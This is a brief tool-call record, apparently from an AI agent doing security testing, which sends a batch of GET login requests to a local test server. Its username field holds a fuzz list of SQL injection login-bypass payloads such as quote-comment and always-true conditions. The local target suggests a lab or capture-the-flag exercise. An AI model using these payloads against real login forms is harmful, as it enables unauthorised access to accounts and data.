# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"批量提交登录基线、SQL注入与数组绕过的 GET 参数变体，比较响应差异","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-body-size":2048,"max-requests":10,"method":"GET","query":{"password":"{{list::row(test|x|x|x|x|x|x)}}","username":"{{list::row(test|admin|admin'-- -|admin' or '1'='1|admin' or 1=1-- -|admin\" or \"1\"=\"1|admin'||'1'='1)}}"},"timeout":10,"url":"http://127.0.0.1:32964/index.php"}}
```

